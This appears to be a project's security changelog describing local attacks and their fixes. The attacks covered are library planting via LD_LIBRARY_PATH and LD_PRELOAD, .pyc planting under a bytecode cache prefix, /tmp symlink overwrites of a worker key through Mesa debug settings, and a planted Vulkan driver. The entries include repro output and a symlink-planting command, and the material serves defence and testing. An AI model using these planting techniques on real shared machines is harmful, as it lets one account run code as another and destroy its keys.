- **7b, libraries loaded later:** every folder `LD_LIBRARY_PATH` names, and every folder inside it (glibc also looks in `glibc-hwcaps/x86-64-v3` and similar), follows rules 1 and 2 (nobody else can add or change files, the sticky bit is no excuse, since adding a new `libsqlite3.so.0` is the attack); folders above follow rule 3; a folder that doesn't exist yet must not be creatable by others. Empty entries are checked as the current folder; entries with `$` are refused (fix: write the folder out in full). Both the value the loader read when Python started (`/proc/self/environ`) and the current `os.environ` value are checked.

Problems carry `[loaded-libs-v1]` (and say which `LD_LIBRARY_PATH` folder they're about). The worker and coordinator check at start with the rest of `code-files-v1`; `python -m app.code_files` reports it too (CI runs it on GitHub's Python).

The same repro after the fix: `problems()` names the folder `/tmp/bnh-ldlib-repro` and the planted `libsqlite3.so.0` as belonging to another user (uid 65534). With `LD_PRELOAD` pointing at the planted file instead, rule 7a names it. With `LD_LIBRARY_PATH` set but sqlite not imported yet, rule 7b still finds both. A clean start here: no problems, about 0.3 s.

**Proof:** `tests/test_loaded_libs.py`, 44 tests (two root-only tests build a real library with gcc, have the real `nobody` account plant it, and show both that the owner's Python really runs it, through `LD_LIBRARY_PATH` and through `LD_PRELOAD`, and that the check names it). 16 deliberate breaks of the new code (map check unwired; library path unwired; empty entries skipped; `;` not a separator; `$` allowed; a missing folder allowed; sticky excusing a missing one; inside not walked; start-up value not read; current value not read; deleted files kept; data mappings counted as code; already-checked files listed again; the program listed again; folders above skipped; tag missing), **16 caught**. Also run as `nobody` (CI runs as an ordinary account): the new tests pass, the root-only ones skip.

**Limits:** like the rest of `code-files-v1`, it runs after Python has started, so a library already planted has already run once; it stops the worker before keys and work but can't undo that run (close the door, and make new keys if others really had access). Folders named inside other libraries (`RUNPATH`/`RPATH`) are only checked once something from them is loaded (7a), not ahead of time. A library replaced after loading can't be looked at. Start only; only the worker and coordinator check (since 0.5.190 also every program that opens a key or sends the operator token, `code-before-keys-v1`). Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

## The bytecode cache folder follows the code rules (0.5.188, `pycache-prefix-v1`)

Code audit, hundred-and-twelfth pass, back from Mesa to the worker's own Python. `code-files-v1` (0.5.138) checks every folder on `sys.path`, because Python runs any `.pyc` there whose header matches the source. But with `PYTHONPYCACHEPREFIX` set (or `python -X pycache_prefix=...`), Python keeps **all** its `.pyc` files in a mirror tree under that one folder instead of in `__pycache__` beside the code, and reads them from there. That folder is not on `sys.path`, so nothing checked it.

**Shown first (0.5.187)**, on this cloud machine with the real `nobody` account. The owner chose `PYTHONPYCACHEPREFIX=/tmp/bnh-pyc-repro` (not made yet). `nobody` made it first and wrote its own cache for `app/screen.py`; the header needs only the source's change time and size, which anyone who can see the file can read. No link is involved, so Ubuntu's `fs.protected_*` switches don't help:

```
planted /tmp/bnh-pyc-repro/home/claude/boatsnhoes.meme/prototype/app/screen.cpython-313.pyc
drwxr-xr-x nobody nogroup /tmp/bnh-pyc-repro
pycache_prefix: /tmp/bnh-pyc-repro
code_files.problems(): []
import app.screen  ->  proof: ran as uid 0
```

**Now (rule 6 in `app/code_files.py`):** when `sys.pycache_prefix` is set, that folder and everything in it follow rules 1 and 2 (yours or root's, nobody else can add or change files; the sticky bit is no excuse) and the folders above it rule 3. A folder that doesn't exist yet must not be one others could create first; here even a sticky `/tmp` counts, since making it first is the attack, and the fix offered is a folder of your own (`mkdir -m 700 ~/.cache/bnh-pycache`) or unsetting the variable. A relative setting is read from the folder the program runs in, as Python does; one naming a file is skipped (Python can't keep caches there). Problems carry `[Python's bytecode cache folder, ...; pycache-prefix-v1]`. The worker and coordinator check it at start with the rest of `code-files-v1`; `python -m app.code_files` reports it too.

The same repro after the fix: `python -m app.code_files` exits 1 with 7 problems, every folder `nobody` made and the planted cache named as `belongs to another user (uid 65534)`. The prefix not made yet under `/tmp`: refused with the "folder of your own" fix. A private `~/.cache/bnh-pycache`, or a `/tmp` folder the owner's own Python made first (755, theirs): OK.

**Proof:** `tests/test_pycache_prefix.py`, 24 tests (one root-only test replays it with the real `nobody` account: the owner's Python really runs the planted cache, the old check returns nothing, the new one names both). 13 deliberate breaks of the new code (unwired; `sys.pycache_prefix` ignored; inside not walked; folders above skipped; no folding; a missing folder allowed; sticky excusing a missing one; another account's parent allowed; default access lists ignored; nearest existing folder not searched; relative not made absolute; tag missing; a file walked as a folder), **13 caught**. Also run as `nobody` (CI runs as an ordinary account): 53 passed, the 3 root-only tests skipped.

**Limits:** the same as `code-files-v1`: it runs after Python has started, so a cache already planted has already run once; it stops the worker before keys and work, it can't undo that run (close the door, and make new keys if others really had access). Start only. Only the worker and coordinator check; the one-off operator tools don't (done in 0.5.190 for the ones that open a key or send the token, `code-before-keys-v1`). Shared libraries Python's own modules load (`libssl`, `libsqlite3`) found through `LD_LIBRARY_PATH` weren't checked: done in 0.5.189 (`loaded-libs-v1`, above). Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

## A recording checks /tmp when a Mesa setting writes there (0.5.187, `record-tmp-v1`)

Code audit, hundred-and-eleventh pass: the limit 0.5.186 left. Some Mesa settings a recording passes name no place at all, yet make the RADV driver write in `/tmp`, spelled out in its code (from the survey of eight Ubuntu Mesa releases in `tests/mesa_survey/`): `RADV_DEBUG=pso_history` writes `/tmp/radv_pso_history.log`, `RADV_DEBUG=hang` writes `/tmp/radv_bo_history.log` (26.2), `MESA_VK_TRACE` (and the older `RADV_THREAD_TRACE`) writes captures named `/tmp/<program>_<date>_<time>.rgp` and so on, and Mesa 20.0's `RADV_SECURE_COMPILE_THREADS` makes `/tmp/radv_server_<id>_<n>`. Anyone can work those names out in advance.

**Shown first (0.5.186)**, on this cloud machine (`fs.protected_symlinks=0`), with the real `gpu_run.run`, the real `nobody` account and a stand-in llama-cli that opens `/tmp/radv_pso_history.log` for writing when `RADV_DEBUG` names `pso_history`, as RADV does at device start (there is no RADV device here, so this part is a stand-in, not the real driver):

```
fs.protected_symlinks = 0  protected_regular = 0
nobody's link: /tmp/radv_pso_history.log -> <owner's keys/worker_key.json>  owner uid 65534
recording: exit_ok True  recorded {'RADV_DEBUG': 'pso_history', ...}
worker key now: 'PSO history: pipeline 0x1234\n'  -> OVERWRITTEN
(same run after `echo 1 > /proc/sys/fs/protected_symlinks`) -> the open fails, key intact
```

So the kernel switch is what stops it; Ubuntu turns it on by default, but a rig shouldn't silently depend on it.

**Now** (rule 15 in `app/gpu_files.py`), before any card is locked or anything is started, when a setting in `TMP_SETTINGS` is present (even empty) or `RADV_DEBUG` names `pso_history`, `hang` or `all` (read the way the worker reads flag lists):

- If nobody else can add files to `/tmp` (a private one), fine.
- If others can, `/tmp` must be the usual root-owned sticky folder (mode 1777), and the kernel's `fs.protected_symlinks`, `fs.protected_hardlinks` and `fs.protected_regular` must all be on (read from `/proc/sys/fs`; unreadable counts as off). They stop, in turn: another account's link being followed, a second name for your key being made, and you writing into another account's file.
- A fixed name already there (`radv_pso_history.log`, `radv_bo_history.log`, only for the flag that writes it) must be a plain file of yours (or root's) with one name: a link, a folder, another account's file or a file with hard links is refused, even with the switches on.

Any problem refuses the recording (exit 2, no report, each tagged `(record-tmp-v1)`), naming the switches to turn on (`sudo sysctl -w fs.protected_symlinks=1 fs.protected_hardlinks=1 fs.protected_regular=2`) or the settings to take out:

```
refused: record-files-v1: ... RADV_DEBUG=pso_history makes Mesa write in /tmp under names anyone can work out (links followed), and the kernel switches that stop another account's link or file there being used are off (fs.protected_symlinks=0, fs.protected_regular=0); turn them on (...) or take out RADV_DEBUG=pso_history (record-tmp-v1) ...
worker key now: '{"secret":"owner key"}' -> key intact
```

Every report now carries `command.tmp_rule: "record-tmp-v1"`. `gpu_files.TMP_NAMES` lists every `/tmp` name in the surveyed drivers with its kind (`fixed`, `worked out`, `random` from `mkstemp`, or `checked by Mesa` for 26.2's own folder, `tmp-folder-v1`), and a test fails when a new Mesa release adds one nobody has looked at.

**Proof:** `tests/test_record_tmp.py`, 46 tests: what counts as writing in `/tmp` (each setting, empty values, flag spellings, `all`, look-alike flags), every surveyed `/tmp` name classified and matched to its setting, the worker still never passing any of them, each switch off or unreadable, a private `/tmp`, a `/tmp` without the sticky bit or owned by another account (the real one must be root's; a stand-in may be yours, so the tests also run as a normal user, as CI does), a `/tmp` that can't be checked, fixed names already there (a link, a folder, a hard link, another account's file, your own file passing, only the flag's own name checked), the recording refused (also via `--env`, on the command line with no report), nothing locked first, the switches never read when nothing writes in `/tmp`, and three with the **real `nobody` account** (the old overwrite replayed with the check taken out; `nobody`'s link at the fixed name refused; and one that follows the **real kernel's switches**: off here, so refused; also run once with the switches turned on for a moment: there the recording ran and the kernel refused the write; key intact both ways). 6 fail with the check unwired from the recording; the other 40 test the new check itself, which didn't exist before. Broke it on purpose 16 ways (unwired, switches ignored, unreadable counted as on, the hard-link switch dropped, `all` or capitals not read, fixed names unchecked, another account's file / a hard link / a link / a folder allowed, the sticky bit or root ownership not required, empty values ignored, `tmp_rule` missing, a private `/tmp` treated as shared): **16 of 16 caught.**

**Limits:** names made from the time can't be checked ahead, so for those the kernel's switches are the protection; this rule only makes sure they are on. Captures Mesa writes in `/tmp` get your normal file permissions, so other accounts may be able to *read* them (they show the size and timing of the job); delete them after debugging. `RADV_DEBUG=dump_trap_handler` and `dumpibs` write under the dump folder in HOME (already checked), not `/tmp`. Where each name comes from was read from Mesa's code and driver text; no RADV driver wrote one here. Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here.

## A recording checks the places Mesa's debugging settings name (0.5.186, `record-paths-v1`)

Code audit, hundred-and-tenth pass: the limit 0.5.185 left. The worker never passes Mesa's debugging settings (dump, log and trace files, shader replacement folders: `gpu-files-v1`, `gpu-writes-v1`), but `python -m app.gpu_run` does on purpose: they are debugging knobs, and the recorder is the debugging tool. Until now it only *recorded* them.

**Shown first (0.5.185)**, on this cloud machine with a real Mesa 26.0.8 driver (`lavapipe`, the CPU driver in `/opt/lavapipe`), a stand-in llama-cli that starts Vulkan and builds one compute pipeline (as llama.cpp does), the real `gpu_run.run` and the real `nobody` account. Mesa names each dumped GPU program after the shader's hash, which anyone can work out from llama.cpp's own shaders:

```
MESA_SPIRV_DUMP_PATH=<shared folder, chmod 777>
nobody: ln -s <owner's keys/worker_key.json> shared/0xe3fa4e...1594.comp
gpu_run.run(...)  -> exit 0
recorded: {'MESA_SPIRV_DUMP_PATH': '/tmp/bnh-paths-repro/shared'}
worker key now: 03022307 (140 bytes) -> OVERWRITTEN (with SPIR-V)

MESA_SPIRV_READ_PATH=<same folder>, nobody's file at that name
gpu_run.run(...)  -> output "pipeline failed -4"   (nobody chose what Mesa built)
```

The first wrecks any file the rig owner can write (the worker key, a ledger, a report). The second lets another account choose the GPU program the recording runs, so a record could "show" something that never happened.

**Now** (rule 14 in `app/gpu_files.py`, read from the Mesa 25.2.8 and 26.2.8 sources, and 21.2.6 for the older RADV names), before any card is locked or anything is started, each held-back setting that names a place is checked (relative names from the folder the recording runs in):

- **Folders** Mesa writes or reads files in (`MESA_SPIRV_DUMP_PATH`, `MESA_SPIRV_FAIL_DUMP_PATH`, `MESA_SPIRV_READ_PATH`, `MESA_SHADER_READ_PATH`): must exist, be yours or root's, nobody else can add files (sticky bit or not, because the names can be worked out), no folder above others can swap. In a folder Mesa *reads* from, every file must be yours or root's and unchangeable by others.
- **Files** (`MESA_LOG_FILE`, `MESA_GPU_TRACEFILE`, `RADV_BVH_STATS_FILE`, `RADV_TRACE_FILE`, the trace trigger files Mesa deletes, `RADV_FORCE_VRS_CONFIG_FILE`, `RADV_SPM_COUNTERS_CONFIG`, the shader-database list file): the folder holding it follows the folder rule; an existing file must be yours or root's and unchangeable by others. Writing to a device such as `/dev/null` is fine.
- **Shader-database names** (`MESA_DISK_CACHE_READ_ONLY_FOZ_DBS` and each line of its `_DYNAMIC_LIST` file): Mesa reads them inside the shader cache folder, which is already checked, so a name may not leave it with `..`.

Any problem refuses the recording (exit 2, no report, every problem listed, each tagged `(record-paths-v1)`):

```
refused: record-files-v1: ... other users can add files to the folder named by MESA_SPIRV_DUMP_PATH (/tmp/bnh-paths-repro/shared); run: chmod go-w /tmp/bnh-paths-repro/shared, then check every file in it is yours (record-paths-v1). ...
```

After `chmod go-w`, the file `nobody` left in the read folder is still refused ("belongs to another user (uid 65534)"). The same runs after the fix: key intact, nothing built from `nobody`'s file. A dump folder of your own (`mkdir -m 700`) still gets its dump. Every report now carries `command.paths_rule: "record-paths-v1"`. Every held-back setting is either one of these or listed in `gpu_files.NOT_PLACES` with what it is (a switch, a number, a card id), and a test fails if a new one is added without saying which.

**Proof:** `tests/test_record_paths.py`, 47 tests: every place setting in a shared (and sticky) folder, a missing folder, a folder under one others can swap, a folder of another account, relative names, the empty value, files others can change in a read folder (and links out of it), too many files, files in shared folders, existing files others can change, links to shared folders, devices, database names with `..` (in the setting and in the list file, and a huge or missing list), the recording refused (also via `--env`, from a relative folder, on the command line with no report), nothing locked first, your own places still recording, the worker still never passing them, and four with the **real lavapipe driver and the real `nobody` account** (the old overwrite replayed, then refused; the replacement shader refused before and after `chmod go-w`; a private dump folder still dumped). **35 of the 47 fail with the check taken out** (the other 12 check things that were already true, such as your own places passing). Broke it on purpose 16 ways (unwired, folders or files or existing files or the folder of a file unchecked, sticky allowed, missing folder allowed, read folder's files unchecked, relative names from the wrong folder, `..` allowed, list file unread, checked against your shell instead of the program's environment, checked after the card lock, `paths_rule` missing, rule tag missing, a held-back name left unclassified): **16 of 16 caught.**

**Limits:** like the other file rules, this protects you from *other accounts*, not root or programs running as you. Some held-back settings name no place but make Mesa write in `/tmp` under fixed or time-made names (`RADV_DEBUG=pso_history`, `MESA_VK_TRACE`, `RADV_THREAD_TRACE`); a recording still passed them, so on a rig where the kernel's `fs.protected_symlinks` is off (it is on in stock Ubuntu) a link planted in `/tmp` could still be written through. Closed in 0.5.187 (`record-tmp-v1`, above). What Mesa reads was taken from its source code (three releases); only the SPIR-V dump and replacement were seen happening, on the CPU driver. No GPU ran here.

## A recording only runs what no other account can change (0.5.185, `record-files-v1`)

Code audit, hundred-and-ninth pass: the limit 0.5.184 left (`gpu_run` passed `XDG_RUNTIME_DIR` untouched) led to a bigger gap. Every file rule from `run-files-v1` (0.5.137) to `gpu-drirc-v1` (0.5.178) was wired into the **worker** only. `python -m app.gpu_run`, the Phase 3 tool you'll run first on the rig, checked none of them: not the program, not the model file, not the GPU driver files, Vulkan layers, loader settings, `.drirc` or shader cache the program loads.

**Shown first (0.5.184)**, on this cloud machine with the real Vulkan loader (libvulkan 1.3.275), a stand-in program that starts Vulkan the way llama.cpp does, and the real `nobody` account, which put a "driver" (a manifest and a library) in a shared folder (`chmod 777`) named by `VK_DRIVER_FILES`:

```
shared drivers folder: 0o777   manifest owner uid: 65534 (nobody)
gpu_run.run([stand-in, -f, prompt.txt], VK_DRIVER_FILES=<shared folder>)
exit_ok: True
recorded: {'VK_DRIVER_FILES': '<shared folder>'}
findings: ..., "Settings from your shell that can change what runs were recorded (VK_DRIVER_FILES) ..."
planted code ran: True  ('my own test prompt', written by uid 0)
```

`nobody`'s code ran inside the recorded program **as the rig's owner** (root here) and read the prompt file. It could as well have read the worker key, or changed the output so the record "proves" something false. The report hashed the program and listed the setting, so it looked complete.

**Now**, before any card is locked or anything is hashed or started, `gpu_run` runs the worker's checks on the environment the program will really get (your shell plus `--env`):

- the program, along the path as written and the real one behind any link (`run-files-v1`: yours or root's, nobody else can change it, no folder above it others can swap files in);
- every file an argument names, the same way (the model, a prompt file; `--model=path` counts too);
- `VK_DRIVER_FILES`/`VK_ICD_FILENAMES`, `MESA_SHADER_CACHE_DIR`, HOME and the loader's folders under it, the loader's settings file and Mesa's `.drirc` (`gpu-files-v1`, `gpu-home-v1`, `gpu-settings-v1`, `gpu-drirc-v1`).

Any problem stops the recording with every problem listed and exit 2; no report is written:

```
refused: record-files-v1: another account on this machine could change code or files this test would run or load, as you, and the report couldn't say what really ran: other users can add files to the Vulkan drivers folder named by VK_DRIVER_FILES (...); run: chmod go-w ..., then check every file in it is yours. These are the checks the worker makes before every AI job (python -m app.gpu_files checks the driver part on its own). Nothing was run or written.
```

An `XDG_RUNTIME_DIR` that isn't a private folder of yours (mode 700) is **not passed** to the program, as for the worker (`runtime-dir-v1`); the run goes on, the report has `command.runtime_dir` with the reason and a finding says so. Every report now carries `command.files_rule: "record-files-v1"`. Your own driver folder, model and program still run and are recorded as before.

**What stays the same, on purpose:** `gpu_run` is the debugging tool, so it still passes the Mesa/RADV settings the worker holds back (debug flags, dump and log paths, shader replacement folders) and records them in `command.inherited_settings`. Those name folders too: since 0.5.186 the places they name are checked first (`record-paths-v1`, next section up).

**Proof:** `tests/test_record_files.py`, 26 tests: the planted driver with the real loader and the real `nobody` (also given through `--env`), a planted layer under a shared HOME, a shared drivers folder, shader cache, HOME, a missing HOME, a program others can change or in a shared folder, a link in a shared folder to a safe program, argument files (also after `=`), nothing locked before the check, every problem listed at once, your own files still running, the runtime folder (shared, 755, 750, 1777, given with `--env`, private, empty), the same runtime rule as the worker, and the command line (exit 2, no report) and `--help`. **23 of the 26 fail on 0.5.184** (the other 3 check things that were already true). Broke it on purpose 12 ways (no driver, argument or program check, program checked by its real path only, checked against your shell instead of the program's environment, refusal unwired, runtime folder passed, its finding or record missing, an empty one passed, `files_rule` missing, check moved after the card lock): **12 of 12 caught.** `tests/test_run_env.py` now gives its recordings a real private HOME and a real driver manifest of its own (its made-up `/srv/rig` and `/usr/share/...` paths are refused now, as they should be).

**Limits:** like the other file rules, this protects you from *other accounts*, not root or programs running as you. It checks files when the recording starts; a program that later opens files its arguments don't name (a second model, a config file) isn't covered. No GPU ran here; the RX 470s still need Phase 3.

## The runtime folder llama-cli gets must be private (0.5.184, `runtime-dir-v1`)

Code audit, hundred-and-eighth pass: the limit 0.5.183 left. When Mesa can't make its shared-memory file with `memfd_create`, it makes a randomly named file in **`$XDG_RUNTIME_DIR`**, and unlike its own `/tmp` folder it **never checks who owns that folder**. llama-cli was handed `XDG_RUNTIME_DIR` exactly as the worker's shell had it.

**Shown first (0.5.183)**, on this cloud machine with a real Mesa 26.0.8 driver (the `lavapipe` CPU driver in `/opt/lavapipe`, which has the same fallback and uses it when the device starts and for every exportable allocation), the environment the real `llm_runner.child_env` built, `memfd_create` made to fail with a small `LD_PRELOAD` stand-in (as on a kernel or sandbox without it), and the real `nobody` account renaming every `mesa-shared-*` file it saw in a shared (0777) folder:

```
XDG_RUNTIME_DIR handed to llama-cli: /home/claude/xdg-demo/shared   start-up note: []
Mesa made its memory files in: /home/claude/xdg-demo/shared
100 runs -> 20 files left behind, under names nobody chose (kept-0 ... kept-19), 1 MiB each
```

Each leftover is the driver's copy of GPU memory (for llama-cli: model buffers and the prompt's tokens). It's owner-only, so `nobody` couldn't read it (`cat` -> Permission denied), but it stays on disk after the job, in a folder another account controls, where the worker's clean-up never looks.

**The rule** comes from the XDG Base Directory spec itself ("MUST be owned by the user, and he MUST be the only one having read and write access to it. Its Unix access mode MUST be 0700"). `XDG_RUNTIME_DIR` is passed to llama-cli only when it is:

- a full path to a folder (a link is judged by the folder it leads to),
- owned by the account running the worker (not even root's),
- mode `700`: no access at all for group or others (an access list can't add any then),
- in folders above it nobody else can swap (sticky folders like `/tmp` are fine).

Otherwise it is **held back, not refused**: AI jobs still run, and the start-up note and `python -m app.gpu_files` say what's wrong:

```
XDG_RUNTIME_DIR is set but is never passed to llama-cli (runtime-dir-v1: /srv/shared is open to other accounts (mode 777); it must be mode 700).
```

Mesa then falls back to `memfd_create` or its own `/tmp/xdg-runtime-mesa-<uid>`, which it checks (`tmp-folder-v1`). The same 100 runs after the fix: Mesa's files went to `/tmp/xdg-runtime-mesa-0`, **0 left behind** in the shared folder. The usual `/run/user/<uid>` that a login makes (mode 700, yours) passes unchanged. An empty `XDG_RUNTIME_DIR` is dropped without a note (it names no folder).

**Proof:** 24 new test cases in `tests/test_gpu_files.py` (199 in the file): private folders, links, sticky parents pass; every mode with a group or other bit, a missing folder, a relative path, a file, another account's folder (root-only test) and a folder others can swap are held back; the start-up note and the command-line note; and the real runner with a stand-in llama-cli that prints what it was handed (`700` -> passed, `777`/`755` -> unset). **23 of the 24 fail or error on 0.5.183** (5 of those only because the test fixture names the new setting). Broke it on purpose 9 ways (no mode check, group access allowed, no owner check, no check of the folders above, `llm_runner` unwired, no start-up note, note without the reason, `lstat` instead of `stat`, an empty value passed): 9 caught.

**Limits:** `memfd_create` was made to fail with a stand-in, and the race was won by a tight loop on a 2-core machine (20 of 200 files); on a normal rig `memfd_create` works and none of this runs. The driver used here is lavapipe, not RADV (no AMD card); the survey shows RADV has the same fallback from 26.2. Like the other file rules, this protects you from *other accounts*, not root or programs running as you. `gpu_run` (the one-run test recorder) still passed your shell's `XDG_RUNTIME_DIR` to the program it records; 0.5.185 closed that (`record-files-v1`, above).

## Mesa's own folder in `/tmp` is checked by Mesa itself (0.5.183, `tmp-folder-v1`)

Code audit, hundred-and-seventh pass: the lead 0.5.182 left open. Every Mesa 26.2 driver (the RADV one included) has a **fixed** name in `/tmp`, `/tmp/xdg-runtime-mesa-<uid>`. A fixed name in a folder every account can write to is how `pso_history` could be turned against the worker's key, so this one needed a real answer, not a guess.

**What Mesa does with it**, read from the RADV driver's machine code in Ubuntu's `mesa-vulkan-drivers_26.2.8-2ubuntu1` (sha256 matches the survey; unpacked, nothing installed or run). The function is named in its own error messages, `get_or_create_user_temp_dir`, and one place in the driver calls it:

1. Make a shared-memory file with `memfd_create` (a file that lives only in memory, with no name in any folder). If that works, which it does on any normal Linux, **nothing below runs**.
2. Only if it fails: use `$XDG_RUNTIME_DIR` if set, else `/tmp/xdg-runtime-mesa-<uid>`.
3. For the `/tmp` folder: `stat` it; if it's missing, `mkdir` it with mode `700`; if it exists but **isn't a folder** or **isn't owned by the account running llama-cli**, give up ("exists but is not a directory" / "exists but has wrong owner").
4. Make the file with `mkostemp` (a fresh random name, readable only by you) and delete its name at once.

So another account that makes the folder first only stops this fallback; it can't read the shared memory or point it at a file. A planted *link* to one of your own folders passes the owner check (`stat` follows links), but the random file made and removed there overwrites nothing, and Ubuntu's default `fs.protected_symlinks` stops Mesa following another account's link in `/tmp` at all. Releases before 26.2 don't read `XDG_RUNTIME_DIR` in RADV: `memfd_create` only (22.0.1 onward).

**What shipped (tests and notes, no change to what the worker does):**
- `tests/mesa_survey/make_mesa_survey.py` now also records, per release, `memfd_create`, `XDG_RUNTIME_DIR`, the file name pattern, the `/tmp` folder name and Mesa's two refusal messages. Rebuilt from all eight packages; everything else in the survey is byte for byte the same.
- `tests/test_gpu_files.py`: the `/tmp` folder moves from "open" to "looked at", with its reason. **New rule for the future:** any release in the survey, or the Mesa installed on CI or a rig, that has the fixed folder name but not Mesa's owner check (or `memfd_create`) fails the tests. A Mesa that one day drops the check gets noticed instead of trusted.
- `app/gpu_files.py`: the reading written up in the module notes.

**Proof:** 4 new tests (175 in `test_gpu_files.py`, all pass with Ubuntu 24.04's real Mesa 25.2.8 installed); **2 fail with 0.5.182's survey**, which didn't record the check. Broke it on purpose: a copy of the real 26.2.8 RADV driver with the owner-check message changed by one letter fails the installed-driver check; the unchanged driver passes; a release with the folder name and any one of the three guards missing, or listed for another release only, is caught.

**Limits:** read from machine code, not watched: making `memfd_create` fail needs the 26.2 driver running, which needs a newer Ubuntu than this machine (and an AMD card for RADV). `XDG_RUNTIME_DIR` was still passed to llama-cli untouched (0.5.184 closed that, `runtime-dir-v1`, above), and Mesa doesn't check *that* folder's owner; with a shared one, the worst seen is the owner-only file left behind there (if another account renames it before Mesa deletes the name) or the fallback failing. That only matters if `memfd_create` fails first. No GPU ran here; the RX 470s still need Phase 3.

## Debug flags that write files never reach llama-cli (0.5.182, `debug-flags-v1`)

Code audit, hundred-and-sixth pass (a lead 0.5.180 left). `RADV_DEBUG` is a list of flags (`nodcc,zerovram`...), mostly workarounds a rig may need, so it was reviewed as harmless and passed to llama-cli. But a few flags make the AMD driver write files, and some of those files have **fixed names in `/tmp`**, a folder every account can write. The drivers of eight Ubuntu Mesa releases say where (now recorded in `tests/mesa_survey/mesa_survey.json`, `evidence`):

| Flag | Writes | Releases |
|---|---|---|
| `pso_history` | `/tmp/radv_pso_history.log` | 25.2.8 (what Ubuntu 24.04 ships today), 26.2.8 |
| `hang` | `/tmp/radv_bo_history.log` (at device start), plus hang reports in `<HOME>/radv_dumps_<pid>_<time>/` | 26.2.8; reports since 21.2.6 |
| `dump_trap_handler` | a dump (`trap_handler.log` in the report folder, most likely) | 25.0.3 to 26.2.8 |
| `dumpibs` | a dump (where not confirmed) | 26.2.8 |

`all` switches on every flag. A fixed name in `/tmp` is the `gpu-writes-v1` hole again: another account makes `/tmp/radv_pso_history.log` a link to the worker's key before llama-cli starts, and the driver's write wrecks the key. Linux's `fs.protected_symlinks`/`fs.protected_regular` (on in Ubuntu's defaults) block that, but they are off on many machines (this cloud machine included), so the rig shouldn't depend on them.

Shown first on 0.5.181, through `llm_runner.child_env` (what llama-cli is handed) and the start-up note:

```
RADV_DEBUG=pso_history  -> reached llama-cli | start-up note: []
RADV_DEBUG=hang         -> reached llama-cli | start-up note: []
RADV_DEBUG=all          -> reached llama-cli | start-up note: []
```

**The rule.** A flag list naming a flag that writes files (`gpu_files.WRITE_FLAGS`: today `RADV_DEBUG` with `hang`, `pso_history`, `dump_trap_handler`, `dumpibs`), or `all`, is **held back whole**, like the other held-back settings: AI jobs still run, and the start-up note and `python -m app.gpu_files` say which flags to take out:

```
RADV_DEBUG is set but is never passed to llama-cli (debug-flags-v1: pso_history writes files).
```

Flags are read the way Mesa reads them (split on commas and spaces), plus `;`, `:` and tabs, ignoring case: a spelling Mesa ignores is held back too, never one it obeys let through. Only whole flags count (`nohang`, `hangs` don't). A list without such a flag (`RADV_DEBUG=nodcc,zerovram`) is passed exactly as it is; nothing is rewritten. Use the debug flags with `gpu_run` if you need them.

**A standing check for `/tmp` names too.** The survey now also lists every `/tmp/...` name in the RADV driver of each release (13 of them). A test gives each a reason it's safe (captures named from the time that only a held-back capture switch writes, `XXXXXX` names filled in fresh, names only held-back settings use), and **fails when a new release, CI's Mesa or a rig's Mesa has a `/tmp` name nobody has looked at**. One was listed as open: `/tmp/xdg-runtime-mesa-<n>` (26.2 only, a folder Mesa makes when `XDG_RUNTIME_DIR` is unset); 0.5.183 looked at it (`tmp-folder-v1`, below). `make_mesa_survey.py` rebuilds the file byte for byte (format `bnh-mesa-survey/2`; the names part is unchanged).

**Proof:** 25 new test cases in `tests/test_gpu_files.py` (171 in the file, all pass with the real Mesa 25.2.8 installed), including the real worker path with a stand-in llama-cli that prints the `RADV_DEBUG` it got. Broke it on purpose 11 ways (a flag left out, a misspelled flag, `all` not read, split on commas only, case compared, the start-up note missing it, `llm_runner` unwired, part of a word counted, the note not naming the flags, and both survey readers loosened or tightened): 11 caught.

**Limits:** found by reading the drivers' text, not by watching them: RADV only starts on an AMD card, so none of these files was seen being written here. Which flag switches on 26.2's `/tmp/radv_bo_history.log` is inferred (`hang`, which drives RADV's hang reports; the string sits in the driver's start-up code); if it's another flag, the `/tmp` names test still lists the file. Where `dump_trap_handler` and `dumpibs` write wasn't confirmed; they're held back because their names say they dump, and losing debug output costs a compute run nothing. `RADV_PERFTEST` and the other flag lists still pass (no file-writing flag found in them). Like the other file rules, this protects you from *other accounts*, not from root or programs running as you.

## Card numbers mean the same card in every worker (0.5.181, `device-order-v1`)

Code audit, hundred-and-fifth pass (the lead 0.5.180 left). A worker pinned with `LLM_VK_DEVICE=N` locks `card-N` (`card-lock-v1`, so two rigs can't share a card) and tells llama-cli to use Vulkan card number N (`GGML_VK_VISIBLE_DEVICES=N`). That number counts in the list Vulkan hands out, so it only names the same physical card if every worker on the rig gets the same list. Mesa's **device-select layer** (installed with Mesa and switched on for every Vulkan program) rearranges that list from two settings llama-cli used to receive with the other `MESA_*` ones:

- `MESA_VK_DEVICE_SELECT=vid:did` moves the first card with that id to the front, and every other card moves down one. Without it the layer puts the card the screen is plugged into first, so on two identical RX 470s with the screen on the second card, setting it swaps card 0 and card 1.
- `MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE=1` hides every card but the first.

Shown on 0.5.180 on this cloud machine with the real loader (libvulkan 1.3.275), Mesa's real device-select layer and two Mesa 25.2.8 lavapipe (CPU) "cards", through `llm_runner.run` with `LLM_VK_DEVICE=1`:

```
(no device setting)                           -> llama-cli sees 2 cards, asked for card 1
MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE=1   -> llama-cli sees 1 card,  asked for card 1
MESA_VK_DEVICE_SELECT=10005:0                  -> passed to llama-cli
```

So if one worker's `.env` has a select setting (say, copied from a desktop guide) and the other's doesn't, worker A's "card 0" can be worker B's "card 1": both run on one physical card while each holds a different card's lock, exactly what `card-lock-v1` exists to stop.

Now `app/gpu_files.py` holds both back (`CHANGES_ORDER`), like the file settings: `llm_runner` never passes them to llama-cli, and the worker's start-up note and `python -m app.gpu_files` say `NAME is set but is never passed to llama-cli (device-order-v1)`. Dropped, never refused: AI jobs still run. **`LLM_VK_DEVICE` is how you pick a card.** `MESA_VK_DEVICE_SELECT_DEBUG` only prints the list, so it still passes. `DRI_PRIME`, `NODEVICE_SELECT` and the loader's own `VK_LOADER_*` settings (which can also reorder, filter or switch off drivers and layers) were never passed to llama-cli.

